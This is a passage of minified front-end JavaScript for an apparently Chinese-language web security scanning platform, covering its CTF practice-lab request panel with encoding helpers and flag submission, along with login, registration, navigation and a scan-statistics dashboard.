x=y.target.closest("[data-id]");x&&Ft(x.dataset.id)}),(i=Y("lab-send"))==null||i.addEventListener("click",Pi),(s=Y("lab-flag-submit"))==null||s.addEventListener("click",Hi),(r=Y("lab-hint-btn"))==null||r.addEventListener("click",Rr),(a=Y("lab-reset"))==null||a.addEventListener("click",Fr),(o=Y("lab-b64-enc"))==null||o.addEventListener("click",()=>Gt("b64-enc")),(n=Y("lab-b64-dec"))==null||n.addEventListener("click",()=>Gt("b64-dec")),(l=Y("lab-url-enc"))==null||l.addEventListener("click",()=>Gt("url-enc")),(u=Y("lab-url-dec"))==null||u.addEventListener("click",()=>Gt("url-dec")),(g=Y("lab-path"))==null||g.addEventListener("keydown",y=>{y.key==="Enter"&&Pi()}),(c=Y("lab-flag-input"))==null||c.addEventListener("keydown",y=>{y.key==="Enter"&&Hi()}),(p=Y("lab-live-copy"))==null||p.addEventListener("click",async()=>{var x;const y=await zi(((x=Y("lab-live-url"))==null?void 0:x.textContent)||"");Ee(y?"地址已复制，可直接粘进浏览器或 Burp。":"复制失败，手动选中复制。",y?"ok":"bad")}),(v=Y("lab-live-open"))==null||v.addEventListener("click",()=>{var I;const y=(I=Y("lab-live-url"))==null?void 0:I.textContent;if(!y)return;const x=y.includes("?")?"&":"?",w=encodeURIComponent(xt()||"");window.open(`${y}${x}lab_token=${w}`,"_blank","noopener")}),(b=Y("lab-live-links"))==null||b.addEventListener("click",y=>{var I;const x=y.target.closest(".lab-live-link");if(!x)return;const w=x.getAttribute("data-path")||"/";Y("lab-path").value=w,Y("lab-method").value=String(((I=x.querySelector(".lab-live-method"))==null?void 0:I.textContent)||"GET"),Ee(`已填入 ${w}，点「发送」。`)}),(h=Y("lab-burp-copy"))==null||h.addEventListener("click",async()=>{var x;const y=await zi(((x=Y("lab-burp-text"))==null?void 0:x.textContent)||"");Ee(y?"完整请求已复制，粘进 Repeater 即可。":"复制失败，手动选中复制。",y?"ok":"bad")}),(m=Y("lab-burp-copy-hdr"))==null||m.addEventListener("click",async()=>{const y=await zi(`Authorization: Bearer ${xt()||""}`);Ee(y?"认证头已复制。":"复制失败，手动选中复制。",y?"ok":"bad")}),In=!0,Fi(),ji())}async function Fi(){const e=Y("lab-list");if(e){e.textContent="载入中…";try{const t=await me("/api/ctf/challenges");if(!t||!t.success)throw new Error(t&&t.error);Ke=t.data.challenges||[],Ri=t.data.stats||Ri,mi(),Ke.length&&!Ce?Ft(Ke[0].id):Ce&&Ft(Ce)}catch(t){e.textContent=ye(t)?"登录后可进入靶场":"加载失败："+(t.message||"未知错误")}}}function mi(){const e=Y("lab-list");if(!e)return;if(!Ke.length){e.innerHTML='<p class="lab-empty">暂无关卡</p>';return}const t=new Map;Ke.forEach(i=>{t.has(i.category)||t.set(i.category,[]),t.get(i.category).push(i)}),e.innerHTML=[...t.entries()].map(([i,s])=>{const r=s.map(a=>{const o=Number(dt[a.id]||0)>=100;return`
          <button class="lab-challenge ${Ce===a.id?"selected":""} ${o?"solved":""}" data-id="${Le(a.id)}">
            <span class="lab-ch-mark">${o?"✓":"○"}</span>
            <span class="lab-ch-body">
              <span class="lab-ch-title">${Le(a.title)}</span>
              <span class="lab-ch-cat">${Le(a.difficulty)}</span>
            </span>
          </button>`}).join("");return`<div class="lab-group"><div class="lab-group-head">${Le(i)}</div>${r}</div>`}).join(""),Kl()}function Kl(){const e=Ri.total||Ke.length,t=Ke.filter(o=>Number(dt[o.id]||0)>=100).length,i=Y("lab-done");i&&(i.textContent=`${t}/${e}`);const s=Y("lab-prog-fill");s&&e&&(s.style.width=Math.round(t/e*100)+"%",s.classList.toggle("full",t>=e));const r=new Set(Ke.filter(o=>Number(dt[o.id]||0)>=100).map(o=>o.category)),a=Y("lab-cats");a&&(a.textContent=String(r.size))}function Ft(e){const t=Ke.find(s=>s.id===e);if(!t)return;Ce=e,ei=0,Ot=[],mi(),Y("lab-current-title").textContent=t.title,Y("lab-current-cat").innerHTML=`<span class="lab-diff ${Xl[t.difficulty]||"easy"}">${Le(t.difficulty)}</span><span class="lab-current-catname">${Le(t.category)}</span>`,Y("lab-brief").textContent=t.brief||"",Y("lab-objective").innerHTML=`<b>目标</b>${Le(t.objective||"")}`;const i=t.starter||{};Y("lab-method").value=String(i.method||"GET").toUpperCase(),Y("lab-path").value=i.path||"/",Y("lab-headers").value=Object.entries(i.headers||{}).map(([s,r])=>`${s}: ${r}`).join(`
`),Y("lab-body").value=i.body||"",Y("lab-flag-input").value="",Y("lab-resp-status").textContent="未发送",Y("lab-resp-status").className="",Y("lab-resp-body").textContent="点「发送」看靶站怎么回你。",Y("lab-resp-body").classList.add("placeholder"),Y("lab-hint-list").innerHTML="",Y("lab-hint-btn").textContent=t.hint_count?`看提示（0/${t.hint_count}）`:"本关无提示",Y("lab-hint-btn").disabled=!t.hint_count,Y("lab-result").innerHTML=Number(dt[e]||0)>=100?'<p class="lab-empty ok">这关你已经通关了，想重打可以直接发请求。</p>':'<p class="lab-empty">拿到 flag 后提交，才算通关。</p>',id(t),Ee("改好参数就点「发送」。")}const Yl="http://127.0.0.1:8011";function Ql(e){return/^(tauri|asset):/i.test(e)||/tauri\.localhost|asset\.localhost/i.test(e)}function Mr(){let e="";try{e=window.location.origin||""}catch{e=""}return!e||Ql(e)?Yl:e}function ed(e){const t=e.starter||{},i=String(t.path||"/"),s=i.startsWith("/")?i:"/"+i;return`${Mr()}/lab/${e.id}${s==="/"?"/":s}`}function td(e){const t=e.starter||{},i=String(t.method||"GET").toUpperCase(),s=String(t.path||"/");let r="127.0.0.1:8011";try{r=new URL(Mr()).host||r}catch{}const a=xt()||"<token>",o=[`${i} /lab/${e.id}${s==="/"?"/":s} HTTP/1.1`,`Host: ${r}`];o.push(`Authorization: Bearer ${a}`),Object.entries(t.headers||{}).forEach(([l,u])=>o.push(`${l}: ${u}`)),o.push("Accept: */*");const n=t.body||"";return n?`${o.join(`
`)}

${n}`:`${o.join(`
`)}
`}function id(e){const t=Y("lab-live-url");t&&(t.textContent=ed(e));const i=Y("lab-live-links");if(i){const r=e.endpoints||[];i.innerHTML=r.length?r.map(a=>`<button class="lab-live-link" data-path="${Le(a.path)}" title="填到下面的路径框">${Le(a.label||a.path)}<span class="lab-live-method">${Le(a.method||"GET")}</span></button>`).join(""):'<span class="lab-live-none">这一关只有一个入口</span>'}const s=Y("lab-burp-text");s&&(s.textContent=td(e))}async function zi(e){try{return await navigator.clipboard.writeText(e),!0}catch{return!1}}function nd(e){const t={};return String(e||"").split(`
`).forEach(i=>{const s=i.indexOf(":");if(s<=0)return;const r=i.slice(0,s).trim(),a=i.slice(s+1).trim();r&&(t[r]=a)}),t}function rd(e,t){const i=String(t||""),r=Object.entries(e||{}).find(([o])=>o.toLowerCase()==="content-type"),a=String(r&&r[1]||"");return!/multipart\/form-data/i.test(a)||i.includes(`\r
`)?i:i.replace(/\r?\n/g,`\r
`)}async function Pi(){if(!Ce)return;const e=Y("lab-send");e&&(e.disabled=!0),Ee("发送中…");try{const t=nd(Y("lab-headers").value),i=await we("/api/ctf/send",{challenge_id:Ce,method:Y("lab-method").value,path:Y("lab-path").value,headers:t,body:rd(t,Y("lab-body").value)});if(!i||!i.success)throw new Error(i&&i.error);sd(i.data)}catch(t){Ee(hi(t,"请求失败"),"bad")}finally{e&&(e.disabled=!1)}}function sd(e){var r;Ot=e.flags||[];const t=Y("lab-resp-status"),i=Y("lab-resp-body");t.textContent=`HTTP ${e.status} · ${e.length} 字节`,t.className=e.status<300?"ok":e.status<500?"warn":"bad";const s=Object.entries(e.headers||{}).map(([a,o])=>`${a}: ${o}`).join(`
`);if(i.classList.remove("placeholder"),i.textContent=(s?s+`

`:"")+(e.body||""),Ot.length){Ee("响应里出现了 flag，复制它填到下面提交（也可以点一键填入）。","ok");const a=Y("lab-result");a.innerHTML=`<div class="lab-flag-found">发现 flag：<code>${Le(Ot[0])}</code><button class="lab-btn" id="lab-flag-fill">填入</button></div>`,(r=Y("lab-flag-fill"))==null||r.addEventListener("click",()=>{Y("lab-flag-input").value=Ot[0],Y("lab-flag-input").focus()})}else Ee("看看响应内容，flag 还没出来。")}function ad(e){const t=new TextEncoder().encode(e);let i="";return t.forEach(s=>{i+=String.fromCharCode(s)}),btoa(i)}function od(e){const t=atob(String(e).replace(/\s+/g,"")),i=Uint8Array.from(t,s=>s.charCodeAt(0));return new TextDecoder().decode(i)}const ld={"b64-enc":e=>ad(e),"b64-dec":e=>od(e),"url-enc":e=>encodeURIComponent(e),"url-dec":e=>decodeURIComponent(e)};function Gt(e){const t=Y("lab-tool-output"),i=Y("lab-tool-input");if(!t||!i)return;const s=i.value||"";if(!s.trim()){t.classList.add("placeholder"),t.textContent="先把内容贴到上面的输入框。";return}try{const r=ld[e](s);t.classList.remove("placeholder"),t.textContent=r,Ee("转换好了，直接复制结果用。","ok")}catch(r){t.classList.remove("placeholder"),t.textContent="转换失败："+(r.message||"输入格式不对"),Ee("转换失败，检查一下输入。","bad")}}async function Hi(){if(!Ce)return;const e=(Y("lab-flag-input").value||"").trim();if(!e){Ee("先把 flag 填进来。","bad");return}Ee("校验中…");try{const t=await we("/api/ctf/submit",{challenge_id:Ce,flag:e});if(!t||!t.success)throw new Error(t&&t.error);const i=t.data;i.correct?(Ee("flag 正确，这一关通了。","ok"),dt[Ce]=100,mi(),Y("lab-result").innerHTML=`
        <div class="lab-passed">✓ 通关</div>
        <div class="lab-lesson"><strong>要点</strong><p>${Le(i.lesson||"")}</p></div>`):(Ee("flag 不对，再回去看看响应。","bad"),Y("lab-result").innerHTML=`<div class="lab-failed">✗ 不是这个 flag</div><div class="lab-lesson"><strong>目标</strong><p>${Le(i.objective||"")}</p></div>`)}catch(t){Ee(hi(t,"提交失败"),"bad")}}async function Rr(){if(Ce){ei+=1;try{const e=await me(`/api/ctf/hints?challenge_id=${encodeURIComponent(Ce)}&level=${ei}`);if(!e||!e.success)throw new Error(e&&e.error);const t=e.data;ei=t.level,Y("lab-hint-list").innerHTML=(t.hints||[]).map((i,s)=>`<div class="lab-hint-item"><span class="lab-hint-idx">${s+1}</span><span>${Le(i)}</span></div>`).join(""),Y("lab-hint-btn").textContent=t.has_more?`再看一层（${t.level}/${t.total}）`:`提示已全部展开（${t.level}/${t.total}）`,Y("lab-hint-btn").disabled=!t.has_more}catch(e){Ee(hi(e,"提示加载失败"),"bad")}}}async function Fr(){if(Ce)try{await we("/api/ctf/reset",{challenge_id:Ce}),Ft(Ce),Ee("靶站已重置，可以重新打。")}catch(e){Ee(hi(e,"重置失败"),"bad")}}async function ji(){try{const e=await me("/api/ctf/progress");if(!e||!e.success)return;dt={},(e.data.solved||[]).forEach(t=>{dt[t]=100}),mi()}catch{}}typeof window<"u"&&(window.labSelect=e=>Ft(e),window.labSend=()=>Pi(),window.labSubmitFlag=()=>Hi(),window.labHint=()=>Rr(),window.labReset=()=>Fr(),window.labRefresh=()=>{Fi(),ji()});let Ni=null;const Tn={"en-US":{scanSettings:"Scan settings",language:"界面语言 / Language",autoSave:"Automatically save scan results",darkMode:"Dark mode",scanNotify:"Scan completion notifications"},"zh-CN":{scanSettings:"扫描设置",language:"界面语言 / Language",autoSave:"自动保存扫描结果",darkMode:"深色模式",scanNotify:"扫描完成提醒"}};function Di(e){const t=Tn[e]||Tn["zh-CN"];document.documentElement.lang=e,document.querySelectorAll("[data-i18n]").forEach(s=>{const r=s.getAttribute("data-i18n");t[r]&&(s.textContent=t[r])});const i=document.getElementById("ui-language-select");i&&(i.value=e);try{localStorage.setItem("vs_locale",e)}catch{}}function dd(e){Di(e)}window.setUILanguage=dd;(function(){var t=!1;function i(s){if(!t){t=!0;try{let r=document.createElement("div");r.style.cssText="position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.85);color:#fff;z-index:99999;display:flex;align-items:center;justify-content:center;font-family:system-ui,-apple-system,sans-serif",r.innerHTML='<div style="max-width:500px;padding:30px;background:#1e293b;border-radius:2px;text-align:center;border:1px solid #c75450"><div style="font-size:48px;margin-bottom:12px">!</div><h2 style="margin:0 0 8px;color:#c75450">页面遇到错误</h2><p style="color:#94a3b8;font-size:14px;margin:0 0 16px;line-height:1.6">页面运行过程中出现了未预期的错误，可以刷新页面试试。</p><p style="color:#64748b;font-size:12px;margin:0 0 16px;font-family:monospace;word-break:break-all">'+(s||"未知错误").substring(0,200)+'</p><button onclick="location.reload()" style="background:#4b6eaf;color:#fff;border:none;padding:10px 24px;border-radius:2px;cursor:pointer;font-size:14px;font-weight:600">刷新页面</button></div>',document.body.appendChild(r)}catch(r){console.error("Global error handler failed:",r)}}}window.addEventListener("error",function(s){console.error("Global error:",s.error||s.message),!(s.target&&s.target!==window&&(s.target.tagName==="IMG"||s.target.tagName==="LINK"||s.target.tagName==="SCRIPT"))&&i(s.message||String(s.error))},!0),window.addEventListener("unhandledrejection",function(s){console.error("Unhandled promise rejection:",s.reason)})})();function Oe(e){return document.getElementById(e)||null}function Pr(e){document.readyState==="loading"?document.addEventListener("DOMContentLoaded",e,{once:!0}):setTimeout(e,0)}function Ln(e,t){let i=document.getElementById(e),s=document.getElementById(t);!i||!s||i.addEventListener("change",function(){typeof window.updateScanStartState=="function"&&window.updateScanStartState()})}function cd(){Ln("auth-check-step1","scan-btn-step1"),Ln("auth-check","scan-btn");try{pd()}catch(e){console.warn("restoreAuthCheckbox error:",e)}}var Lt=!1;function pd(){let e=!1;try{e=localStorage.getItem("vs_auth_checked")==="true"}catch{}let t=document.getElementById("auth-check-step1"),i=document.getElementById("auth-check"),s=document.getElementById("batch-auth-check");if(e){Lt=!0,t&&(t.checked=!0),i&&(i.checked=!0),s&&(s.checked=!0),Lt=!1;let a=document.getElementById("scan-btn-step1"),o=document.getElementById("scan-btn"),n=document.getElementById("batch-go-btn");a&&(a.disabled=!1),o&&(o.disabled=!1),n&&(n.disabled=!1)}function r(a,o){a&&a.addEventListener("change",function(){if(Lt)return;let n=a.checked;Lt=!0,o.forEach(function(c){c&&(c.checked=n)}),Lt=!1;let l=document.getElementById("scan-btn-step1"),u=document.getElementById("scan-btn"),g=document.getElementById("batch-go-btn");l&&(l.disabled=!n),u&&(u.disabled=!n),g&&(g.disabled=!n);try{localStorage.setItem("vs_auth_checked",n?"true":"false")}catch{}})}r(t,[i,s]),r(i,[t,s]),r(s,[t,i])}function he(e){if(e==null)return"";let t=document.createElement("div");return t.appendChild(document.createTextNode(String(e))),t.innerHTML}function Dt(e){if(!e)return"未知错误";if(typeof e.error=="string"&&e.error)return e.error;if(typeof e.detail=="string"&&e.detail)return e.detail;if(typeof e.message=="string"&&e.message)return e.message;if(Array.isArray(e.detail)&&e.detail.length>0){let t=e.detail.map(function(i){return i&&typeof i.msg=="string"?i.msg:i&&typeof i=="string"?i:""}).filter(Boolean);if(t.length>0)return t.join("；")}return"未知错误"}function An(e,t){let i=Oe(e);i&&(t?(i.disabled=!0,i.dataset.originalText=i.dataset.originalText||i.textContent,i.innerHTML='<span class="spinner" style="width:16px;height:16px;margin-right:6px;border-color:rgba(255,255,255,0.3);border-top-color:#fff"></span>'+he(i.dataset.originalText)):(i.disabled=!1,i.dataset.originalText&&(i.textContent=i.dataset.originalText)))}as(function(){typeof kt=="function"&&kt()});function Hr(e){let t=e||0,i=Oe("home-hero-version");i&&fetch(Pn+"/api/version").then(function(s){return s.ok?s.json():null}).then(function(s){let r=s&&(s.version||s.data&&s.data.version);if(r){i.textContent="Version "+r;return}throw new Error("no version in response")}).catch(function(){t<6&&setTimeout(function(){Hr(t+1)},1200)})}async function oi(){let e=document.getElementById("auth-challenge-question"),t=document.getElementById("auth-challenge-question-reg"),i=document.getElementById("auth-challenge-token"),s=document.getElementById("auth-challenge-token-reg"),r=document.getElementById("login-challenge-answer"),a=document.getElementById("reg-challenge-answer");try{let o=await fe("/api/auth/challenge",{skipAuthExpiry:!0}),n=await Qe(o);n&&n.data&&(n=n.data),e&&(e.textContent="验证码："+(n.question||"请先刷新验证码")),t&&(t.textContent="验证码："+(n.question||"请先刷新验证码")),i&&(i.value=n.token||""),s&&(s.value=n.token||""),r&&(r.value=""),a&&(a.value="")}catch{e&&(e.textContent="验证码加载失败，请刷新页面")}}function ud(){oi()}function jr(e){let t=document.getElementById("auth-guest"),i=document.getElementById("auth-register"),s=document.getElementById("auth-reset"),r=document.getElementById("auth-logged");e==="register"?(t&&(t.style.display="none"),i&&(i.style.display="block"),s&&(s.style.display="none"),r&&(r.style.display="none"),oi()):e==="login"?(oi(),t&&(t.style.display="block"),i&&(i.style.display="none"),s&&(s.style.display="none"),r&&(r.style.display="none")):e==="reset"&&(t&&(t.style.display="none"),i&&(i.style.display="none"),s&&(s.style.display="block"),r&&(r.style.display="none"))}function kt(){let e=document.getElementById("auth-guest"),t=document.getElementById("auth-register"),i=document.getElementById("auth-reset"),s=document.getElementById("auth-logged"),r=document.getElementById("scan-login-tip"),a=document.getElementById("api-token-input");if(le()){e&&(e.style.display="none"),t&&(t.style.display="none"),i&&(i.style.display="none"),s&&(s.style.display="block"),r&&(r.style.display="none");let o=ns(),n=document.getElementById("auth-display-name");n&&(n.textContent=o||"用户");let l=document.getElementById("auth-user-role"),u=ss();l&&(l.textContent=u==="admin"?"系统管理员":rs()==="admin"?"团队管理员":"已登录");let g=document.getElementById("admin-logs-menu");if(g&&(g.style.display=u==="admin"?"flex":"none"),a){let c=xt();a.value=c||"令牌 不可用"}}else{e&&(e.style.display="block"),t&&(t.style.display="none"),i&&(i.style.display="none"),s&&(s.style.display="none"),r&&(r.style.display="block"),a&&(a.value="登录后显示 令牌");let o=document.getElementById("admin-logs-menu");o&&(o.style.display="none")}typeof window.updateScanStartState=="function"&&window.updateScanStartState(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()}function fd(){if(!le()){z("请先登录","error");return}let e=document.getElementById("api-token-input");if(!e||!e.value||e.value.indexOf("登录")!==-1||e.value==="令牌 不可用"){z("令牌 不可用，请重新登录","error");return}navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(e.value).then(function(){z("令牌 已复制","success")}).catch(function(){z("复制失败","error")}):z("浏览器不支持自动复制，请手动选择文本复制","error")}function gd(){if(!le()){z("请先登录后再修改密码"),jr("login");return}let e=document.getElementById("reset-new-password"),t=document.getElementById("reset-new-password2"),i=document.getElementById("reset-error");if(!e||!t){z("密码重置表单加载失败");return}let s=e.value,r=t.value;if(i&&(i.textContent=""),!s||s.length<6){i&&(i.textContent="新密码至少 6 个字符");return}if(s!==r){i&&(i.textContent="两次密码不一致");return}fe("/api/reset-password",{method:"POST",body:JSON.stringify({new_password:s})}).then(Qe).then(function(a){a.success?(z("密码已修改，请用新密码登录"),Nr()):i.textContent=Dt(a)||"修改失败"}).catch(function(a){i&&(i.textContent="修改失败: "+a.message)})}function Bn(){let e=document.getElementById("login-username"),t=document.getElementById("login-password");document.getElementById("auth-challenge-token"),document.getElementById("login-challenge-answer");let i=document.getElementById("login-error");if(!e||!t){z("登录表单加载失败");return}let s=e.value.trim(),r=t.value.trim();if(i&&(i.textContent=""),!s||!r){i&&(i.textContent="请输入用户名和密码");return}fe("/api/login",{skipAuthExpiry:!0,method:"POST",body:JSON.stringify({username:s,password:r})}).then(Qe).then(function(a){let o=a.token||a.data&&a.data.token,n=a.username||a.data&&a.data.username||s;if(o){Hn(o),jn(a.role||a.data&&a.data.role||"member");try{localStorage.setItem("vs_system_role",a.system_role||a.data&&a.data.system_role||"user")}catch{}try{localStorage.setItem("vs_username",n)}catch{}kt(),lt(),je(),typeof window.updateScanCreditsHint=="function"&&window.updateScanCreditsHint(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon(),z("登录成功，欢迎 "+n),bi("scan"),setTimeout(function(){typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()},0)}else i&&(i.textContent=Dt(a)||"登录失败")}).catch(function(a){i&&(i.textContent="登录失败: "+a.message)})}function Xt(){let e=document.getElementById("reg-username"),t=document.getElementById("reg-email"),i=document.getElementById("reg-phone"),s=document.getElementById("reg-password"),r=document.getElementById("reg-password2"),a=document.getElementById("register-error");if(!e||!s||!r){z("注册表单加载失败");return}let o=e.value.trim(),n=t?t.value.trim():"",l=i?i.value.trim():"",u=s.value.trim(),g=r.value.trim(),c=document.getElementById("auth-challenge-token-reg")||document.getElementById("auth-challenge-token"),p=document.getElementById("reg-challenge-answer");if(a&&(a.textContent=""),!o||!u){a&&(a.textContent="请输入用户名和密码");return}if(u!==g){a&&(a.textContent="两次密码不一致");return}if(u.length<6){a&&(a.textContent="密码至少 6 个字符");return}let v={username:o,password:u,challenge_token:c?c.value:"",challenge_answer:p?p.value.trim():""};n&&(v.email=n),l&&(v.phone=l),fe("/api/register",{skipAuthExpiry:!0,method:"POST",body:JSON.stringify(v)}).then(Qe).then(function(b){let h=b.token||b.data&&b.data.token,m=b.username||b.data&&b.data.username||o;if(h){Hn(h),jn(b.role||b.data&&b.data.role||"member");try{localStorage.setItem("vs_system_role",b.system_role||b.data&&b.data.system_role||"user")}catch{}try{localStorage.setItem("vs_username",m)}catch{}kt(),lt(),je(),typeof window.updateScanCreditsHint=="function"&&window.updateScanCreditsHint(),typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon(),z("注册成功，欢迎 "+m),bi("scan"),setTimeout(function(){typeof window.refreshScanStartStateSoon=="function"&&window.refreshScanStartStateSoon()},0)}else a&&(a.textContent=Dt(b)||"注册失败")}).catch(function(b){a&&(a.textContent="注册失败: "+on(b))})}function Nr(){qi();try{localStorage.removeItem("vs_username"),localStorage.removeItem("vs_role"),localStorage.removeItem("vs_system_role")}catch{}kt();let e=document.getElementById("nav-alert-badge");e&&(e.style.display="none"),z("已退出登录"),bi("home")}function bi(e){try{if(e==="scan"){let r=document.getElementById("page-home");r&&r.classList.add("active"),document.querySelectorAll(".page").forEach(function(n){n.id!=="page-home"&&n.classList.remove("active")});let a=document.querySelector('.nav-item[data-page="scan"]');a&&a.classList.add("active"),document.querySelectorAll(".nav-item").forEach(function(n){n.getAttribute("data-page")!=="scan"&&n.classList.remove("active")});let o=document.querySelector(".scan-section");o&&o.scrollIntoView({behavior:"smooth",block:"start"}),typeof window.loadDashboard=="function"&&window.loadDashboard();return}let t=document.getElementById("page-"+e);t&&t.classList.add("active"),document.querySelectorAll(".page").forEach(function(r){r.id!=="page-"+e&&r.classList.remove("active")});let i=e==="result"?"scan":e,s=document.querySelector('.nav-item[data-page="'+i+'"]');s&&s.classList.add("active"),document.querySelectorAll(".nav-item").forEach(function(r){r.getAttribute("data-page")!==i&&r.classList.remove("active")}),window.scrollTo({top:0,behavior:"smooth"}),e==="tickets"&&(tl(),et()),e==="assets"&&gi(),e==="evolution"&&an(),e==="billing"&&Or(),e==="wb"&&Wl(),e==="surface"&&Zl(),e==="lab"&&Jl(),e==="home"&&typeof window.loadDashboard=="function"&&window.loadDashboard(),e==="profile"&&(typeof window.updateProfileStats=="function"&&window.updateProfileStats(),typeof je=="function"&&je()),e==="audit"&&typeof window.fillAuditTargetFromScan=="function"&&window.fillAuditTargetFromScan()}catch(t){console.error("navigateTo error:",t)}}function vd(e,t,i,s){if(!t){z("finding 名称缺失","error");return}if(!le()){z("请先登录后再标记误报","error");return}if(e.disabled)return;e.disabled=!0;let r=e.innerHTML;e.innerHTML="提交中...",Zn({scan_id:i||0,finding_name:t,is_false_positive:!!s,is_confirmed:!s}).then(function(a){if(a&&a.success){let o=e.closest(".finding-detail");if(o)if(s){o.classList.add("fp-marked"),o.classList.remove("confirmed");let l=o.querySelector(".finding-detail-header");if(l&&!l.querySelector(".fp-badge")){let g=document.createElement("span");g.className="fp-badge",g.textContent="已被标记为误报",l.appendChild(g)}let u=o.querySelector(".finding-feedback-row");if(u&&!u.querySelector(".fp-reason-text")){let g=document.createElement("span");g.className="fp-reason-text",g.textContent="已标记为误报，将用于优化未来检测",u.appendChild(g)}}else{o.classList.add("confirmed"),o.classList.remove("fp-marked");let l=o.querySelector(".finding-detail-header");if(l&&!l.querySelector(".confirmed-badge")){let g=document.createElement("span");g.className="confirmed-badge",g.textContent="已确认",l.appendChild(g)}let u=o.querySelector(".finding-feedback-row");if(u&&!u.querySelector(".fp-reason-text")){let g=document.createElement("span");g.className="fp-reason-text",g.style.color="#73c990",g.textContent="已确认为真实漏洞，感谢您的反馈",u.appendChild(g)}}(o||document).querySelectorAll(".finding-feedback-row .finding-feedback-btn").forEach(function(l){l.disabled=!0,l.textContent=l.classList.contains("btn-confirm")?"准确":"误报"}),z(s?"已记录为误报，感谢反馈！":"已确认为真实漏洞，感谢反馈！","success")}else e.disabled=!1,e.innerHTML=r,z("提交失败: "+(a&&(a.error||a.detail)||"未知错误"),"error")}).catch(function(a){e.disabled=!1,e.innerHTML=r,ve(a,"提交失败: "+a.message)})}function an(){if(!le()){let t=document.getElementById("evolution-content");t&&(t.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>请先登录</p><p class="ticket-empty-hint">登录后使用智能学习、主动监控、团队协作与安全顾问</p></div>');return}let e=document.getElementById("evolution-content");e&&(e.innerHTML='<div class="loading">正在读取进化中心数据...</div>'),fe("/api/evolution/dashboard").then(function(t){return t.json()}).then(function(t){t&&t.success?hd(t):e&&(e.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>暂未登录或无数据</p></div>')}).catch(function(t){if(e){if(ye(t)){e.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>请先登录</p><p class="ticket-empty-hint">登录后使用智能学习、主动监控、团队协作与安全顾问</p></div>';return}e.innerHTML='<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>加载失败: '+he(t.message)+"</p></div>"}})}function hd(e){let t=document.getElementById("evolution-content");if(!t)return;let i=Math.round(e.evolution_score||0),s=e.learning||{},r=e.monitoring||{},a=e.team||{},o=s.trend||[],n=s.persistent_issues||[],l=s.recommendations||[],u=s.predicted_next_score,g=i>=80?"#73c990":i>=50?"#f0a732":"#c75450",c="";c+='<div class="evo-score-card">',c+='  <div class="evo-score-label">进化指数</div>',c+='  <div class="evo-score-value" style="color:'+g+'">'+i+"</div>",c+='  <div class="evo-score-bar"><div class="evo-score-fill" style="width:'+i+"%;background:"+g+'"></div></div>',c+='  <div class="evo-score-hint">基于历史扫描、监控告警与团队协作综合计算</div>',c+="</div>",c+='<div class="evo-grid">',c+=Jt("智能学习","","#4b6eaf",[{k:"总扫描次数",v:s.total_scans||0},{k:"平均分",v:s.avg_score||"-"},{k:"最高分",v:s.best_score||"-"},{k:"预测下次",v:u||"-"}],"learning"),c+=Jt("主动监控","","#c75450",[{k:"监控项",v:r.monitors_count||0},{k:"未读告警",v:r.unread_alerts||0},{k:"状态",v:r.monitors_count?"运行中":"未启用"}],"monitoring"),c+=Jt("安全顾问","","#4b6eaf",[{k:"会话记忆",v:"已启用"},{k:"建议数",v:l.length},{k:"响应",v:"实时"}],"ai"),c+=Jt("团队协作","","#73c990",[{k:"加入团队",v:a.teams_count||0},{k:"评论",v:"可发起"},{k:"状态",v:a.teams_count?"已加入":"未加入"}],"team"),c+="</div>",c+='<div class="evo-row">',c+='  <div class="evo-panel">',c+='    <div class="evo-panel-title">评分趋势</div>',o.length===0?c+='    <div class="evo-empty">暂无历史评分，先做一次扫描</div>':(c+='    <div class="evo-trend">',o.forEach(function(p){c+='<div class="evo-trend-item"><div class="evo-trend-score">'+p.score+'</div><div class="evo-trend-date">'+he(p.date||"")+"</div></div>"}),c+="    </div>"),c+="  </div>",c+='  <div class="evo-panel">',c+='    <div class="evo-panel-title">持续问题</div>',n.length===0?c+='    <div class="evo-empty">暂无持续性问题</div>':(c+='    <ul class="evo-list">',n.forEach(function(p){if(typeof p=="string")c+="<li>"+he(p)+"</li>";else if(p&&typeof p=="object"){let v=p.name||p.title||p.issue||JSON.stringify(p),b=p.times?' <span class="evo-empty">×'+p.times+"</span>":"",h=p.severity?' <span class="evo-alert-time">['+he(p.severity)+"]</span>":"";c+="<li>"+he(v)+b+h+"</li>"}else c+="<li>"+he(String(p))+"</li>"}),c+="    </ul>"),c+="  </div>",c+="</div>",c+='<div class="evo-panel">',c+='  <div class="evo-panel-title">个性化建议</div>',l.length===0?c+='  <div class="evo-empty">完成更多扫描后，系统会给出更精准的建议</div>':(c+='  <ul class="evo-recs">',l.forEach(function(p){c+="<li>"+he(p)+"</li>"}),c+="  </ul>"),c+="</div>",r.alerts&&r.alerts.length>0&&(c+='<div class="evo-panel">',c+='  <div class="evo-panel-title">最新告警</div>',c+='  <ul class="evo-alerts">',r.alerts.slice(0,5).forEach(function(p){c+='<li><span class="evo-alert-time">'+he(p.created_at||"")+"</span> - "+he(p.message||"")+"</li>"}),c+="  </ul>",c+="</div>"),t.innerHTML=c}function Jt(e,t,i,s,r){let a='<div class="evo-card" style="border-top:2px solid '+i+`" onclick="showEvolutionDetail('`+r+`')">`;return a+='  <div class="evo-card-head"><span class="evo-card-icon" style="background:#313335;color:'+i+'">'+t+'</span><span class="evo-card-title">'+e+"</span></div>",a+='  <div class="evo-card-items">',s.forEach(function(o){a+='<div class="evo-card-item"><div class="evo-card-k">'+he(o.k)+'</div><div class="evo-card-v">'+he(String(o.v))+"</div></div>"}),a+="  </div>",a+="</div>",a}function md(e){let t="";e==="monitoring"?(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">添加监控</div>',t+='  <div class="evo-detail-form">',t+='    <input id="mon-url" class="evo-input" placeholder="https://示例.com" />',t+='    <input id="mon-freq" class="evo-input" type="number" min="60" value="3600" placeholder="检查频率（秒）" />',t+='    <button class="evo-btn" onclick="createMonitor()">创建监控</button>',t+="  </div>",t+='  <div 